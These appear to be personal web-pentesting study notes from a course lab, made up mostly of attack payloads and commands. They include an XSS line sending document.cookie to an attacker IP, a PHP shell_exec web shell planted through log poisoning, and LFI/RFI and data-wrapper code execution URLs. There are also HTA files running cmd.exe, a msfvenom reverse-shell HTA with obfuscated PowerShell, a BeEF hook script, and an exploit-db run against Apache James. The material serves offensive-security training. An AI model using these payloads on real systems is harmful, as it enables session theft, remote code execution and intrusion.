
# Web Pentesting

9.4.2.4 Stealing Cookies and Session Information 

- Script redirect attacker
- New image setup
- Img src


`<script>new Image().src="http://10.11.0.4/cool.jpg?output="+document.cookie;</script>`

- Powershell admin simulate visit site script

`$username="admin" `\
`$password="p@ssw0rd"`\
`$url_login="127.0.0.1/login.php" `\
`$ie = New-Object -com InternetExplorer.Application `\
`$ie.Visible = $true `\
`$ie.navigate("$url_login")`\
`while($ie.ReadyState -ne 4){ start-sleep -m 1000} `\
`$ie.document.getElementsByName("username")[0].value="$username" `\
`$ie.document.getElementsByName("password")[0].value="$password" `\
`start-sleep -m 10 `\
`$ie.document.getElementsByClassName("btn")[0].click() `\
`start-sleep -m 100 `\
`$ie.Quit() `\
`[System.Runtime.Interopservices.Marshal]::ReleaseComObject($ie)`


`powershell -ExecutionPolicy Bypass -File admin_login.ps1 `



9.4.3.1 Identifying and Exploiting Directory Traversals 

`http://10.11.0.22/menu.php?file=c:\windows\system32\drivers\etc\hosts`


9.4.4.3 Contaminating Log Files 

 

- Log file 

`C:\xampp\apache\logs\access.log `\

`10.11.0.4 - - [30/Nov/2019:13:55:12 -0500] `\
`"GET /css/bootstrap.min.css HTTP/1.1" 200 155758 "http://10.11.0.22/menu.php?file=\\Windows\\System32\\drivers\\etc\\hosts" "Mozilla/5.0 (X11; Linux x86_64; rv:60.0) Gecko/20100101 Firefox/60.0" `\
`10.11.0.4 - - [30/Nov/2019:13:58:07 -0500] "GET /tacotruck.php HTTP/1.1" 200 1189 "http://10.11.0.22/menu.php?file=/" "Mozilla/5.0 (X11; Linux x86_64; rv:60.0) Gecko/20100101 Firefox/60.0" `\
`10.11.0.4 - - [30/Nov/2019:14:01:41 -0500] ""<?php echo '<pre>' . shell_exec($_GET['cmd']) . '</pre>';?>\n" 400 981 "-" "-" `


9.4.4.4 LFI Code Execution 

`http://10.11.0.22/menu.php?file=c:\xampp\apache\logs\access.log&cmd=ipconfig `


9.4.4.6 Remote File Inclusion (RFI) 

`http://10.11.0.22/menu.php?file=http://10.11.0.4/evil.txt `


9.4.4.9 PHP Wrappers 

`http://10.11.0.22/menu.php?file=data:text/plain,<?php echo shell_exec("dir") ?>`


13.2.1 Exploring HTML Applications 

- Simple proof-of-concept  

`<html> `\
`<body> `\
`<script> `\
`var c= 'cmd.exe' `\
`new ActiveXObject('WScript.Shell').Run(c); `\
`</script> `\
`</body> `\
`</html> `


mshta.exe 

`<html> `\
`<head> `\
`<script> `\
`var c= 'cmd.exe' `\
`new ActiveXObject('WScript.Shell').Run(c); `\
`</script> `\
`</head> `\
`<body> `\
`<script> `\
`self.close(); `\
`</script> `\
`</body> `\
`</html> `


13.2.2 HTA Attack in Action  

`sudo msfvenom -p windows/shell_reverse_tcp LHOST=10.11.0.4 LPORT=4444 -f hta-psh -o /var/www/html/evil.hta `

`sudo cat /var/www/html/evil.hta `\
`<script language="VBScript"> `\
`window.moveTo -4000, -4000 `\
`Set iKqr8BWFyuiK = CreateObject("Wscript.Shell") `\
`Set t6tI2tnp = CreateObject("Scripting.FileSystemObject") `\
`For each path in Split(iKqr8BWFyuiK.ExpandEnvironmentStrings("%PSModulePath%"),";") `\
`If t6tI2tnp.FileExists(path + "\..\powershell.exe") Then `\
`iKqr8BWFyuiK.Run "powershell.exe -nop -w hidden -e aQBmACgAWwBJAG4AdABQAHQAcg... `\
`... `


14.2.2.3 The Browser Exploitation Framework (BeEF) 

- BeeF-XSS 

sudo beef-xss 

`[*] Please wait as BeEF services are started. `\
`[*] You might need to refresh your browser once it opens. `\
`[*] UI URL: http://127.0.0.1:3000/ui/panel `\
`[*] Hook: <script src="http://<IP>:3000/hook.js"></script> `\
`[*] Example: <script src="http://127.0.0.1:3000/hook.js"></script> `\
`http://127.0.0.1:3000/ui/panel `


14.3 Putting It All Together  

- Application vulnerable to exploit 

`sudo nmap 10.11.0.128 -p- -sV -vv --open --reason `

`searchsploit james `\
`--------------------------------------- ---------------------------------------- `\
`Exploit Title | Path `\
`| (/usr/share/exploitdb/) `\
`--------------------------------------- ---------------------------------------- `\
`Apache James Server 2.2 - SMTP Denial | exploits/multiple/dos/27915.pl `\
`Apache James Server 2.3.2 - Remote Com | exploits/linux/remote/35513.py `\
`WheresJames Webcam Publisher Beta 2.0. | exploits/windows/remote/944.c `


`python /usr/share/exploitdb/exploits/linux/remote/35513.py 10.11.0.128 `


